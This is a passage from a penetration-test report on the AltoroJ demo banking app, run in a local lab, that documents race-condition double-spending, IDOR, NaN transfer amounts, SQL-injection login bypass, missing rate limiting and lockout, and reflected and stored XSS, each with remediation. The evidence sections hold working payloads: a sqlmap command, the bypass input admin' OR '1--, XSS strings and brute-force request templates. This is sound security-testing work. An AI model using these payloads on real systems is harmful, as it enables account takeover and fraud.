com.ibm.security.appscan.altoromutual.servlet.TransferServlet.doPost(TransferServlet.java:60)
```

#### Impact

An attacker may obtain internal implementation details, including application class names, method names, and source
code line numbers, which could facilitate further attacks.

#### Remediation

- Validate input types and ranges before processing.
- Implement proper exception handling.
- Return generic error messages with appropriate HTTP
  status codes.
- Log detailed stack traces server-side only.


<a id="detail-cand-003"></a>

### <li>F-005 — Race Condition in Fund Transfer Leading to Double-Spending</li>

**Severity:** Critical

**Affected Endpoint:** `POST /altoromutual/bank/doTransfer`

**CWE:** CWE-362 (Concurrent Execution using Shared Resource with Improper Synchronization — 'Race Condition'), CWE-367 (Time-of-check Time-of-use, TOCTOU Race Condition)

**OWASP WSTG Reference:** WSTG-BUSL-06 (Testing for the Circumvention of Work Flows), WSTG-BUSL-08 (Test Business Logic Data Validation — timing-based attacks)

#### Description

The `doTransfer` endpoint does not enforce atomicity between validating an account's available balance and deducting the transferred amount from it. When two identical transfer requests — each specifying an amount equal to the account's full current balance — are issued concurrently (parallel execution), both requests are independently validated against the same pre-transaction balance snapshot and both are processed as successful, rather than the second request being rejected due to insufficient funds after the first has completed.

This violates the fundamental requirement that financial transactions affecting a shared, mutable resource (account balance) must be processed atomically and serially with respect to each other (e.g., via database-level row locking, optimistic concurrency control, or transactional isolation) — a baseline expectation for any system handling monetary operations.

#### Evidence / Proof of Concept

Two identical requests were constructed in Burp Suite (Repeater "Group" / parallel send), both specifying:

```text
fromAccount=800003
toAccount=800002
transferAmount=<800003's current full balance>
transfer=Transfer Money
```

Both requests were sent simultaneously via Burp's "Send group (parallel)" feature. **Both requests returned a response confirming a successful transfer**, despite the account's balance being insufficient to cover both transfers combined. Expected behavior: the first request should succeed, and the second should fail with an insufficient-funds error, since the balance after the first transfer would be zero.

#### Impact

This allows an attacker to withdraw significantly more than an account's actual available balance by sending multiple simultaneous transfer requests, effectively creating funds that do not exist and resulting in a negative or inconsistent account balance. At scale (e.g., firing N parallel requests instead of 2), this could be used to systematically drain far more value from the banking system than the attacker's account legitimately holds, representing a direct and severe financial-integrity risk — this is among the most damaging classes of logic flaws in any financial application, as it undermines the core guarantee that balances are accurately tracked and enforced.

#### Remediation

- Enforce atomicity for all balance-affecting operations using database transactions with appropriate isolation levels (e.g., `SERIALIZABLE`, or row-level locking via `SELECT ... FOR UPDATE`) so that concurrent requests against the same account are processed strictly sequentially.
- Re-validate the account's balance immediately before the deduction step, within the same atomic transaction as the deduction itself, rather than relying on a balance check performed earlier in the request lifecycle.
- Consider optimistic concurrency control (e.g., a version/row-timestamp column) as an alternative or defense-in-depth measure, rejecting a transfer if the account record has been modified since it was last read.
- Add server-side rate limiting / request deduplication (e.g., idempotency keys) on sensitive financial endpoints to reduce the practical exploitability of timing-based duplicate submissions.

---

<a id="detail-cand-004"></a>

### <li>F-006 — Potential Session Fixation Due to Missing Session ID Rotation</li>

**Category:** Authentication & Session Management

**Scope:** Application-Level

**CWE:** CWE-384 — Session Fixation

**Affected Component:** Session Management

**Validation Endpoint:** /altoromutual/bank/showAccount

**Status:** Missing Session ID Rotation Confirmed; Exploitability Pending Validation

**Severity:** Low/Informational

#### Description
The application does not regenerate the JSESSIONID upon successful authentication. Additionally, the same
session ID regains authenticated access after logout and subsequent re-authentication.

#### Impact
A previously known or compromised session ID may regain authenticated access, introducing potential session fixation and session hijacking risks.

#### Remediation
- Regenerate the session ID upon successful authentication.
- Regenerate the session ID upon privilege changes.
- Invalidate the server-side session upon logout.
- Ensure previously issued session IDs cannot regain authenticated access.

---

<a id="detail-f-003"></a>

### <li>F-007 — Broken Object-Level Authorization (IDOR) Leading to Unauthorized Bank Account Access</li>

**Severity:** High

**Affected Endpoint:** `GET /altoromutual/bank/showAccount`

**CWE:** CWE-639 (Authorization Bypass Through User-Controlled Key), CWE-863 (Incorrect Authorization)

**OWASP WSTG Reference:** WSTG-ATHZ-04 (Testing for Insecure Direct Object References), WSTG-ATHZ-02 (Testing for Bypassing Authorization Schema)

**OWASP API Security Top 10:** API1:2023 — Broken Object Level Authorization (BOLA)

#### Description

The `showAccount` endpoint fails to enforce proper object-level authorization when retrieving bank account information. Although the endpoint requires an authenticated session, it does not adequately verify whether the authenticated user is authorized to access the bank account specified by the user-controlled `listAccounts` parameter.

By modifying the account identifier in the request, an authenticated user can retrieve bank account information belonging to other users, including accounts owned by an administrator, without modifying the original `AltoroAccounts` cookie or the authenticated `JSESSIONID`.

This violates the fundamental access control requirement that authentication alone must not grant unrestricted access to application resources. Every request involving a protected resource must be subject to server-side authorization checks based on the authenticated user's identity, resource ownership, and assigned permissions.

#### Evidence / Proof of Concept

Authorization testing was performed using three authenticated user accounts: `jsmith`, `sspeed`, and `admin`.

A legitimate request to retrieve bank account information was intercepted using Burp Suite and sent to Repeater:

```http
GET /altoromutual/bank/showAccount?listAccounts=<authorized_account_id> HTTP/1.1
Host: 127.0.0.1:8082
Cookie: JSESSIONID=<valid_session_token>; AltoroAccounts=<original_cookie_value>
```

The `listAccounts` parameter was subsequently replaced with an account identifier belonging to another user:

```http
GET /altoromutual/bank/showAccount?listAccounts=<unauthorized_account_id> HTTP/1.1
Host: 127.0.0.1:8082
Cookie: JSESSIONID=<valid_session_token>; AltoroAccounts=<original_cookie_value>
```

Both the authenticated `JSESSIONID` and the original `AltoroAccounts` cookie remained unchanged throughout the test.

The following results were observed:

| Test Case | Testing Action | Expected Result | Actual Result | Status |
|---|---|---|---|---|
| Authorized Access | jsmith → jsmith's Account | Granted | Granted | Pass |
| Authorized Access | sspeed → sspeed's Account | Granted | Granted | Pass |
| Horizontal Privilege Escalation | jsmith → sspeed's Account | Denied | Granted | Fail |
| Horizontal Privilege Escalation | sspeed → jsmith's Account | Denied | Granted | Fail |
| Cross-Role Unauthorized Access | sspeed → admin's Account | Denied | Granted | Fail |

**The application returned unauthorized bank account information without requiring any modification to the original session or account-related cookies.**

Expected behavior: the server should verify whether the authenticated user is authorized to access the requested bank account and reject unauthorized requests without disclosing any protected account information.

#### Impact

An authenticated user can bypass object-level access restrictions and retrieve sensitive financial information belonging to other users by manipulating the account identifier supplied to the `showAccount` endpoint.

This vulnerability compromises the confidentiality of customer financial data and undermines the isolation between individual user accounts.

Potential consequences include:

- Unauthorized disclosure of bank account information and associated financial data.
- Horizontal privilege escalation between users with equivalent privileges.
- Unauthorized access to accounts belonging to users with higher privilege levels.
- Potential large-scale disclosure of customer financial information through account identifier enumeration.
- Increased privacy, regulatory, and compliance risks for financial applications.

The vulnerability requires only a valid authenticated session and knowledge of a target account identifier. No session hijacking, cookie tampering, or administrator privileges are required.

#### Remediation

**Required Fix**

- Enforce server-side object-level authorization for every request to the `showAccount` endpoint. Verify that the
  authenticated user owns the requested bank account or has been explicitly granted permission to access it.
- Derive user identity and permissions from trusted server-side data rather than client-controlled parameters or cookies.

**Recommended Security Improvements**

- Consider implementing a centralized, deny-by-default authorization mechanism or authorization-scoped
  database queries.
- Reject unauthorized requests with an appropriate HTTP response, such as `403 Forbidden` or
  `404 Not Found`, without disclosing protected data.

**Regression Testing**

- Add automated authorization regression tests covering cross-user access, cross-role access, and client-side
  authorization data manipulation.

---

<a id="detail-f-004"></a>

### <li>F-008 — Exposure of Unmasked Credit Card Numbers</li>

**Severity:** Low (Preliminary)

**Affected Endpoint:** GET /altoromutual/bank/showAccount

**CWE:** CWE-201: Insertion of Sensitive Information Into Sent Data

#### Description

The application exposes full credit card numbers in the account selection dropdown menu and the corresponding
HTTP response body.

Although displaying available accounts is a legitimate business requirement, exposing full credit card numbers
for account selection is unnecessary.

The application should mask credit card numbers on the server side and use internal account identifiers for
account selection.

#### Remediation

- Mask credit card numbers on the server side, displaying only the last four digits.
- Use internal account identifiers instead of full credit card numbers as dropdown option values.
- Ensure full credit card numbers are not unnecessarily included in the HTTP response body or client-side cookies.

---

<a id="detail-cand-005"></a>

### <li>F-009 — Improper Monetary Input Validation Allows NaN Transfer Amounts</li>

**Severity:** Medium (Preliminary)

**Affected Endpoint:** POST /altoromutual/bank/doTransfer

**Affected Parameter:** transferAmount

**CWE:**
- CWE-20: Improper Input Validation

**OWASP WSTG Reference:**
- WSTG-BUSL-01: Test Business Logic Data Validation

#### Description

The application fails to properly validate special floating-point values supplied to the `transferAmount` parameter.

When `NaN` (Not a Number) is submitted as the transfer amount, the application accepts the input and returns a successful transfer message instead of rejecting the invalid monetary value.

NaN exhibits unusual comparison and arithmetic behavior, which may allow it to bypass conventional numeric range
validation and compromise financial data integrity.

**Request:**
```http
POST /altoromutual/bank/doTransfer

Content-Type: application/x-www-form-urlencoded

fromAccount=800003&toAccount=800002&transferAmount=NaN&transfer=Transfer+Money
```
**Response:**
```http
HTTP 200 OK

NaN was successfully transferred from Account 800003 into Account 800002 at 12/7/26 9:42 AM.
```
**Special Numeric Value Testing Results:**

| Payload | HTTP Status | Application Behavior |
|---|---|---|
| NaN | 200 | Transfer success reported |
| Infinity | 200 | Transaction failed |
| -Infinity | 200 | Transfer amount is invalid |

#### Impact

If the invalid monetary value is persisted or used in subsequent financial calculations, it may result in:

- Bypass of monetary amount validation.
- Corruption of source and destination account balances.
- Invalid financial transaction records.
- Disruption of subsequent financial operations.
- Compromise of financial data integrity.

Actual account balance corruption and transaction persistence require further validation.

#### Remediation

- Reject non-finite numeric values, including NaN, Infinity, and -Infinity, before performing financial operations.
- Use BigDecimal instead of floating-point data types for monetary calculations.
- Enforce server-side validation of monetary values, including allowed range, precision, and business constraints.
- Add regression tests covering special numeric values.

#### Validation Status

Acceptance of NaN and the successful transfer response have been confirmed.

Actual transaction execution and financial data corruption are pending further validation.

---

<a id="detail-f-005"></a>

### <li>F-010 — SQL Injection Leading to Authentication Bypass and Unauthorized Administrator Access</li>

**Severity:** Critical

**Affected Endpoint:** `POST /altoromutual/doLogin`

**Affected Parameter:** `uid`

**CWE:** CWE-89 (Improper Neutralization of Special Elements used in an SQL Command), CWE-287 (Improper Authentication)

**OWASP WSTG Reference:** WSTG-INPV-05 (Testing for SQL Injection), WSTG-ATHN-04 (Testing for Bypassing Authentication Schema)

#### Description

The `doLogin` endpoint is vulnerable to SQL Injection through the user-controlled `uid` parameter. The application fails to properly separate user-supplied input from SQL query logic during the authentication process.

By injecting SQL syntax into the username parameter, an attacker can manipulate the intended SQL query logic and bypass password verification.

Boolean-Based Blind SQL Injection was initially detected using sqlmap. Subsequent manual validation confirmed that the vulnerability could be exploited to bypass authentication and successfully log in as an administrator without providing the correct administrator password.

This vulnerability compromises the application's authentication mechanism and allows unauthorized access to privileged user accounts.

#### Evidence / Proof of Concept

**Automated Vulnerability Detection**

The following sqlmap command was executed against the captured login request:

```bash
sqlmap -r doLogin.txt -p uid,passw --level=1 --risk=1 --batch
```

sqlmap returned the following results:

```text
Parameter: uid (POST)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: uid=jsmith' AND 9977=9977 AND 'PFtW'='PFtW&passw=demo1234&btnSubmit=Login
```

The automated testing identified the `uid` parameter as vulnerable to Boolean-Based Blind SQL Injection.

**Manual Vulnerability Validation**

The vulnerability was subsequently validated manually by injecting SQL syntax into the `uid` parameter and supplying an incorrect password.

The following parameter values were used:

| Parameter | Test Input |
|---|---|
| uid | `admin' OR '1--` |
| passw | `test` |
| btnSubmit | `Login` |

The following result was observed:

| Test Case | Expected Result | Actual Result | Status |
|---|---|---|---|
| SQL Injection-Based Authentication Bypass | Authentication Denied | Successfully Authenticated as admin | Fail |

**The application successfully authenticated the tester as an administrator without requiring the correct administrator password.**

Expected behavior: the server should treat user-supplied credentials strictly as data, prevent modification of SQL query logic, and reject authentication attempts containing invalid credentials.

#### Impact

An attacker can exploit the SQL Injection vulnerability to bypass the application's authentication mechanism and gain unauthorized access to an administrator account.

This vulnerability compromises the application's authentication security boundary and potentially undermines the confidentiality, integrity, and availability of application resources and underlying data.

Potential consequences include:

- Authentication bypass without valid credentials.
- Unauthorized access to administrator accounts.
- Unauthorized access to sensitive customer and financial information.
- Unauthorized execution of privileged administrative functions.
- Unauthorized modification of user accounts and application data.
- Potential unauthorized database access and manipulation, depending on database permissions and supported injection techniques.
- Increased privacy, regulatory, and compliance risks for financial applications.

The demonstrated authentication bypass does not require knowledge of the correct administrator password.

#### Remediation

**Required Fix**

- Replace dynamically constructed SQL queries with parameterized queries using Java `PreparedStatement`.
- Ensure that user-supplied credentials are treated strictly as data rather than executable SQL syntax.
- Ensure that authentication succeeds only after valid credentials have been securely verified.

**Recommended Security Improvements**

- Apply parameterized queries consistently throughout the application.
- Enforce the principle of least privilege for database accounts used by the application.
- Implement appropriate server-side input validation as an additional defense-in-depth measure.
- Prevent disclosure of database error messages and internal implementation details.

**Regression Testing**

- Add automated SQL Injection regression tests covering both username and password parameters.
- Verify that authentication attempts containing SQL Injection payloads and invalid credentials are rejected.
- Verify that legitimate authentication requests with valid credentials continue to function correctly.
- Verify that failed authentication attempts do not establish authenticated or privileged sessions.

---

<a id="detail-f-006"></a>

### <li>F-011 — Missing Rate Limiting on Login Endpoint</li>

**Severity:** Medium

**Affected Endpoint:** `POST /altoromutual/doLogin`

**Affected Parameter:** `uid`, `passw`

**CWE:** CWE-307 (Improper Restriction of Excessive Authentication Attempts)

**OWASP WSTG Reference:** WSTG-ATHN-03 (Testing for Weak Lock Out Mechanism)

#### Description

The application's login endpoint does not appear to implement effective rate limiting to restrict repeated authentication attempts.

During security testing, approximately 10,000 login requests were submitted to the `doLogin` endpoint using Burp Suite Intruder.

All requests received HTTP 302 responses redirecting to `login.jsp`. No observable rate-limiting mechanisms, such as HTTP 429 responses, CAPTCHA challenges, request throttling, or temporary request blocking, were triggered during testing.

This indicates that the application may allow attackers to submit a large number of authentication requests without effective request frequency restrictions.

Approximately 10,000 password attempts were submitted against the same username (jsmith).

The following results were observed:
| Test Case	| Expected Result	| Actual Result	| Status |
|---|---|---|---|
|Repeated Login Attempts |	Requests should be rate-limited	All requests received | HTTP 302 |	Fail |
|Excessive Authentication Requests	| Temporary request restriction	| No observable restriction	| Fail |
|Rate Limit Enforcement	| HTTP 429 or equivalent restriction |	No observable rate limiting	| Fail |

All tested requests returned HTTP 302 responses with consistent response lengths. No observable rate-limiting behavior was identified.

#### Evidence / Proof of Concept

**Automated Testing Using Burp Suite Intruder**

The following endpoint was tested:

```http
POST /altoromutual/doLogin HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded

uid=jsmith&passw=§password§&btnSubmit=Login
```

#### Impact
An attacker may exploit the absence of effective rate limiting to automate large volumes of login attempts against user accounts.

**Potential consequences include:**

- Increased exposure to automated brute-force attacks.
- Increased exposure to password guessing attacks.
- Increased risk of credential stuffing attacks.
- Unauthorized account access if weak or reused passwords are discovered.
- Increased resource consumption caused by excessive authentication requests.



#### Remediation
**Required Fix**

- Implement server-side rate limiting on the login endpoint.
- Restrict the number of authentication attempts within a configurable time window.
- Apply rate limiting based on multiple factors, including source IP address and account identifier.
- Return HTTP 429 Too Many Requests when request limits are exceeded.

**Recommended Security Improvements**

- Implement progressive delays after repeated failed authentication attempts.
- Introduce CAPTCHA or additional verification when suspicious login activity is detected.
- Monitor and log repeated authentication failures.
- Ensure that rate-limiting controls cannot be easily bypassed by manipulating request parameters or Session identifiers.

**Regression Testing**

- Verify that repeated login requests trigger the configured rate limits.
- Verify that requests exceeding the configured threshold are temporarily restricted.
- Verify that legitimate users can still authenticate normally.
- Verify that rate-limiting controls work consistently across different sessions.

---


<a id="detail-f-007"></a>

### <li>F-012 — Missing Account Lockout Mechanism</li>

**Severity:** Medium

**Affected Endpoint:** `POST /altoromutual/doLogin`

**Affected Parameters:** `uid`, `passw`

**CWE:** CWE-307 (Improper Restriction of Excessive Authentication Attempts)

**OWASP WSTG Reference:** WSTG-ATHN-03 (Testing for Weak Lock Out Mechanism)

#### Description

The `doLogin` endpoint does not enforce an effective account lockout mechanism after repeated authentication failures.

During testing, 10,000 password guessing attempts were performed against the same user account by keeping the `uid` parameter fixed and fuzzing the `passw` parameter.

The application continued to accept authentication attempts without locking the targeted account.

The absence of an effective account lockout mechanism may allow an attacker to perform repeated password guessing attacks against user accounts, potentially resulting in unauthorized account access.

#### Evidence / Proof of Concept

**Automated Password Fuzzing**

Password fuzzing was performed using Burp Suite Intruder against the captured login request.

The following parameter configuration was used:

| Parameter | Test Input |
|---|---|
| uid | `jSmith` (Fixed) |
| passw | Password wordlist (10,000 payloads) |
| btnSubmit | `Login` |

The following HTTP request was used as the basis for password fuzzing:

```http
POST /altoromutual/doLogin HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=[REDACTED]

uid=jSmith&passw=§1234§&btnSubmit=Login
```
The passw parameter was configured as the payload position, while the username remained unchanged throughout the test.

No account lockout was observed after 10,000 password guessing attempts against the same user account.

Expected behavior: the server should implement effective controls to restrict excessive authentication attempts and prevent automated password guessing attacks.

#### Impact
The absence of an effective account lockout mechanism may allow an attacker to repeatedly submit password guesses against targeted user accounts.

Without compensating security controls, such as rate limiting or progressive authentication delays, this weakness increases the likelihood of successful brute-force and dictionary attacks.

**Potential consequences include:**
- Automated brute-force attacks against user accounts.
- Dictionary attacks targeting weak or commonly used passwords.
- Increased risk of unauthorized account access.
- Potential compromise of privileged administrator accounts.
- Unauthorized access to sensitive customer and financial information following successful account compromise.
- Unauthorized execution of financial transactions following successful account compromise.
- Increased privacy, regulatory, and compliance risks for financial applications.
The likelihood of successful account compromise depends on password strength and the effectiveness of other authentication security controls.

#### Remediation

**Required Fix**
- Implement server-side restrictions on excessive failed authentication attempts.
- Enforce appropriate rate limiting on the authentication endpoint.
- Implement temporary account lockout or progressive authentication delays after repeated failed login attempts.
- Ensure that authentication attempt restrictions cannot be bypassed simply by establishing a new session.
- Implement secure account recovery mechanisms to prevent account lockout from becoming a denial-of-service vector.

**Recommended Security Improvements**
- Implement multi-factor authentication (MFA), particularly for privileged accounts.
- Implement risk-based authentication controls.
- Enforce strong password policies and prevent the use of commonly compromised passwords.
- Monitor and log repeated authentication failures.
- Generate security alerts when suspicious authentication activity is detected.
- Consider CAPTCHA or additional verification challenges when suspicious activity is identified.
- Apply authentication attempt restrictions using appropriate account-based and source-based controls.

**Regression Testing**
- Add automated regression tests covering repeated failed authentication attempts.
- Verify that excessive authentication attempts trigger the configured security controls.
- Verify that authentication attempt restrictions remain effective across different sessions.
- Verify that temporary account lockout or authentication delays function according to the configured security policy.
- Verify that legitimate users can recover access through secure account recovery mechanisms.
- Verify that authentication restrictions do not introduce unnecessary account denial-of-service risks.
- Verify that suspicious authentication activity is properly logged and monitored.
- Verify that legitimate authentication requests with valid credentials continue to function correctly under normal conditions.

---


<a id="detail-doc-001"></a>

### <li>F-013 — Reflected Cross-Site Scripting (XSS) in Feedback Submission Function</li>

**Severity:** Medium (Preliminary)

**Affected Endpoint:** `POST /altoromutual/sendFeedback`

**Vulnerable Parameters:** `name`, `email_addr`

**CWE:** CWE-79 (Improper Neutralization of Input During Web Page Generation)

**OWASP WSTG Reference:** WSTG-INPV-01 (Testing for Reflected Cross Site Scripting)

**OWASP Top 10:** A03:2021 — Injection

#### Description

The feedback submission functionality is vulnerable to Reflected Cross-Site Scripting (XSS) due to insufficient output encoding of user-controlled input.

The application accepts user-supplied values through the `name` and `email_addr` parameters and reflects them in the feedback acknowledgment response without adequately neutralizing HTML or JavaScript content.

As a result, malicious input can be interpreted as executable JavaScript rather than plain text by the browser.

This violates the security requirement that untrusted user input must be appropriately encoded according to its output context before being rendered in a web page.

#### Evidence / Proof of Concept

A legitimate feedback submission request was used as the baseline for testing.

XSS testing was performed independently against the `name` and `email_addr` parameters while keeping the remaining request parameters unchanged.

The following results were observed:

| Test Case | Vulnerable Parameter | Expected Result | Actual Result | Status |
|---|---|---|---|---|
| Reflected XSS | `name` | User input rendered as plain text without JavaScript execution | JavaScript successfully executed in the browser | Fail |
| Reflected XSS | `email_addr` | User input rendered as plain text without JavaScript execution | JavaScript successfully executed in the browser | Fail |

**JavaScript execution was successfully verified through both the `name` and `email_addr` parameters.**

##### Evidence 1: Reflected XSS via the `name` Parameter

<b>Request</b>
```http
POST /altoromutual/sendFeedback HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded

cfile=comments.txt&name=<img+src=1+onerror=alert(1)>&email_addr=testuser1@gmail.com&subject=test+subject&comments=test+question&submit=+Submit+
```

<b>Response</b>
```http
	 
		 <p>Thank you for your comments, <img src=1 onerror=alert(1)>.  They will be reviewed by our Customer Service staff and given the full attention that they deserve. 
		  
			 Our reply will be sent to your email: testuser1@gmail.com
		
		</p>
```

![alt text](./images/reflected_xss_name.png)

##### Evidence 2: Reflected XSS via the `email_addr` Parameter
<b>Request</b>
```http
POST /altoromutual/sendFeedback HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded

cfile=comments.txt&name=jonh+smith&email_addr=<svg><animate+onbegin=alert(1)+attributeName=x+dur=1s>&subject=test+subject&comments=test+question&submit=+Submit+
```

<b>Response</b>
```http
	<div class="fl" style="width: 99%;">
		
		 <h1>Thank You</h1>
		 
		 <p>Thank you for your comments, jonh smith.  They will be reviewed by our Customer Service staff and given the full attention that they deserve. 
		 
			However, the email you gave is incorrect (<svg><animate onbegin=alert(1) attributename=x dur=1s>) and you will not receive a response.
		
		</p>
		
		</div>
    </td>	
</div>
```

![alt text](./images/reflected_xss_email.png)

Expected behavior: the application should render user-supplied values as non-executable text by applying appropriate context-aware output encoding.

#### Impact

The vulnerability allows user-controlled JavaScript to execute within the application's origin.

If an attacker successfully induces a victim to submit a crafted feedback request, malicious JavaScript could execute within the victim's browser security context.

Potential consequences include:

- Unauthorized actions within a victim's authenticated session.
- Unauthorized access to sensitive information accessible through client-side scripts.
- Manipulation of application content and user interface elements.
- Credential phishing through deceptive forms or application content.
- Redirection of users to malicious websites.
- Potential compromise of the confidentiality and integrity of user data.

Given the financial nature of the application, successful exploitation against an authenticated user could potentially expose sensitive financial information or facilitate unauthorized banking operations.

JavaScript execution has been confirmed. However, victim-side exploitation, sensitive data disclosure, and unauthorized banking operations have not been independently demonstrated.

#### Remediation

**Required Fix**

- Apply context-aware output encoding to all user-controlled data before rendering it in HTML responses.
- Ensure that the `name` and `email_addr` parameters are safely encoded when displayed on the feedback acknowledgment page.
- Avoid directly embedding untrusted input into executable HTML or JavaScript contexts.

**Recommended Security Improvements**

- Implement server-side input validation based on the expected format, length, and business requirements of each parameter.
- Apply consistent output encoding across all feedback-related pages and other application components that render user-controlled data.
- Consider implementing a restrictive Content Security Policy (CSP) as an additional defense-in-depth measure.
- Use established security libraries or templating mechanisms that support automatic output encoding.

**Regression Testing**

- Add automated XSS regression tests covering both the `name` and `email_addr` parameters.
- Verify that HTML and JavaScript content is rendered as non-executable text.
- Verify that encoded and Unicode input cannot bypass output encoding controls.
- Ensure that legitimate feedback submissions continue to function correctly after remediation.

--- 


<a id="detail-doc-002"></a>

### <li>F-014 — Stored Cross-Site Scripting (XSS) in Administrative Feedback Review Function</li>

**Severity:** High (Preliminary)

**Affected Endpoints:**

- `POST /altoromutual/sendFeedback` — Injection Point
- `GET /altoromutual/admin/feedbackReview.jsp` — Execution Point

**Vulnerable Parameters:** `name`, `email_addr`

**Affected Source Files:**

- `OperationsUtil.java`
- `WebContent/admin/feedbackReview.jsp`
- `WebContent/WEB-INF/app.properties`

**CWE:** CWE-79 (Improper Neutralization of Input During Web Page Generation)

**OWASP WSTG Reference:** WSTG-INPV-02 (Testing for Stored Cross Site Scripting)

**OWASP Top 10:** A03:2021 — Injection

**Status:** Confirmed

**Prerequisite:** Feedback retention must be enabled through the `enableFeedbackRetention` configuration property.

#### Description

The customer feedback submission and administrative feedback review functionality is vulnerable to Stored Cross-Site
Scripting (XSS).

When feedback retention is enabled, user-controlled input submitted through the `name` and `email_addr` parameters is persisted in the application database.

The administrative feedback review page subsequently retrieves and renders the stored feedback data without appropriate context-aware HTML output encoding.

As a result, malicious JavaScript stored in the database can execute when an administrator accesses the feedback review page.

Unlike Reflected XSS, this vulnerability does not require the victim to submit a crafted request. The malicious content is persisted by the application and subsequently executed when the affected page is rendered.

#### Source Code Analysis

Security-focused source code review was performed to trace the feedback data flow from user input to database persistence and subsequent HTML rendering.

**1. Feedback Persistence — `OperationsUtil.java`**

Source code review identified that the feedback submission function stores user-controlled feedback data in the database when `enableFeedbackRetention` is enabled.

Although SQL escaping is applied to user-controlled input, SQL escaping does not provide protection against XSS.

The stored data remains untrusted and must be appropriately encoded when subsequently rendered in an HTML context.

```java
	public static String sendFeedback(String name, String email,
			String subject, String comments) {
		
		if (ServletUtil.isAppPropertyTrue("enableFeedbackRetention")) {
			email = StringEscapeUtils.escapeSql(email);
			subject = StringEscapeUtils.escapeSql(subject);
			comments = StringEscapeUtils.escapeSql(comments);

			long id = DBUtil.storeFeedback(name, email, subject, comments);
			return String.valueOf(id);
		}

		return null;
	}
```

**2. Unsafe HTML Rendering — `admin/feedbackReview.jsp`**

The administrative feedback review page retrieves store feedback data and directly embeds user-controlled values within HTML table cells (`<td></td>`) without appropriate HTML output encoding.

This allows stored HTML and JavaScript content to be interpreted by the browser rather than rendered as non-executable text.

```jsp
<% if (ServletUtil.isAppPropertyTrue("enableFeedbackRetention")){%>
		<br><br>
		<h1>Customer feedback submissions</h1>
		<p>
		<% 
		
		ArrayList<Feedback> feedbackDetails = ServletUtil.getAllFeedback();
		
		for (int i=0; i<feedbackDetails.size();i++){
			
		%>
			<table border=0>
			  <tr>
			    <td align=right>Feedback ID:</td>
			    <td valign=top><%=feedbackDetails.get(i).getFeedbackID() %></td>
			  </tr>
			  <tr>
			    <td align=right>Customer Name:</td>
			    <td valign=top><%=feedbackDetails.get(i).getName() %></td>
			  </tr>
			  <tr>
			    <td align=right>Customer Email Address:</td>
			    <td valign=top><%=feedbackDetails.get(i).getEmail() %></td>
			  </tr>
			  <tr>
			    <td align=right>Customer Subject:</td>
			    <td valign=top><%=feedbackDetails.get(i).getSubject() %></td>
			  </tr>
			  <tr>
			    <td align=right valign=top>Customer Question/Comment:</td>
			    <td><%=feedbackDetails.get(i).getMessage()%></td>
			  </tr>
			</table>
			<hr>
		<% } %>
		</p>
		<% } %>
```

**3. Configuration Dependency — `app.properties`**

Both `OperationsUtil.java` and `admin/feedbackReview.jsp` use the `enableFeedbackRetention` configuration property to control feedback retention and review functionality.

The configuration property was identified in:

`WebContent/WEB-INF/app.properties`

Feedback retention was enabled in the local laboratory environment to validate the vulnerability.

```properties
#### enableFeedbackRetention property turns on AltoroJ functionality to store feedback information in its database
### This allows for demonstration of persistent XSS attacks.
#### WARNING: Enabling this function and then running AppScan on AltoroJ will likely trash the database and make AltoroJ unusable
#### You will need to either manually delete the database every time or enable database.reinitializeOnStart and restart Tomcat

enableFeedbackRetention=true
```

**4. Vulnerable Data Flow**

User-controlled feedback input
→ Feedback submission endpoint
→ OperationsUtil.java
→ SQL escaping
→ Database persistence
→ Administrative feedback review page
→ Unsafe HTML rendering
→ JavaScript execution in administrator's browser

#### Root Causes Identified

| Security Control | Status | Observation |
|---|---|---|
| SQL Escaping | Present | SQL escaping is applied during feedback processing but does not prevent XSS. |
| Context-Aware HTML Output Encoding | Missing | Stored user-controlled data is directly rendered within HTML table cells. |
| Stored Data Trust Boundary | Improperly Handled | Data retrieved from the database is rendered without treating it as untrusted input. |
| Feedback Retention | Configuration-Dependent | The vulnerable stored feedback functionality is enabled through `enableFeedbackRetention`. |

#### Evidence / Proof of Concept

Stored XSS was validated in the local laboratory environment with feedback retention enabled.

Testing was performed independently against the `name` and `email_addr` parameters.

The submitted feedback was persisted by the application. Subsequent access to the administrative feedback review
page triggered JavaScript execution.

The following results were observed:

| Test Case | Injection Parameter | Execution Point | Expected Result | Actual Result | Status |
|---|---|---|---|---|---|
| Stored XSS | `name` | `/admin/feedbackReview.jsp` | Stored input rendered as non-executable text | JavaScript executed when reviewing stored feedback | Fail |
| Stored XSS | `email_addr` | `/admin/feedbackReview.jsp` | Stored input rendered as non-executable text | JavaScript executed when reviewing stored feedback | Fail |

**Evidence 1: Stored XSS via the `name` Parameter**

```http
POST /altoromutual/sendFeedback HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded
Content-Length: 149

cfile=comments.txt&name=<img+src%3d1+onerror%3dalert(1)>&email_addr=testuser2%40gmail.com&subject=test+subject&comments=test+comment&submit=+Submit+
```


![alt text](./images/stored_xss_name.png)

**Evidence 2: Stored XSS via the `email_addr` Parameter**

```http
POST /altoromutual/sendFeedback HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded
Content-Length: 140

cfile=comments.txt&name=shan+shan&email_addr=<details+open+ontoggle=alert(1)>&subject=test+subject+2&comments=test+comment+2&submit=+Submit+
```

![alt text](./images/stored_xss_email.png)

**Stored JavaScript execution was successfully verified through both the `name` and `email_addr` parameters when
accessing the administrative feedback review page.**

Expected behavior: the application should treat all stored user-controlled data as untrusted and apply appropriate context-aware output encoding before rendering it in the administrative interface.

#### Impact

The vulnerability allows malicious JavaScript to be persisted through the customer feedback submission
functionality and subsequently executed within the administrative interface.

Because the execution point is an administrative page, successful exploitation may affect users with elevated
application privileges.

Potential consequences include:

- Execution of unauthorized actions within an authenticated administrator's session.
- Unauthorized access to sensitive information accessible through client-side scripts.
- Manipulation of administrative interface content.
- Potential unauthorized execution of privileged administrative operations.
- Credential phishing through deceptive administrative interface elements.
- Persistent exposure of administrators to malicious content until the affected feedback records are removed.
- Potential compromise of the confidentiality and integrity of application resources.

Unlike Reflected XSS, Stored XSS may affect multiple users who subsequently access the affected page without requiring each victim to submit a crafted request.

Given the financial nature of the application and the privileged context of the affected administrative page,
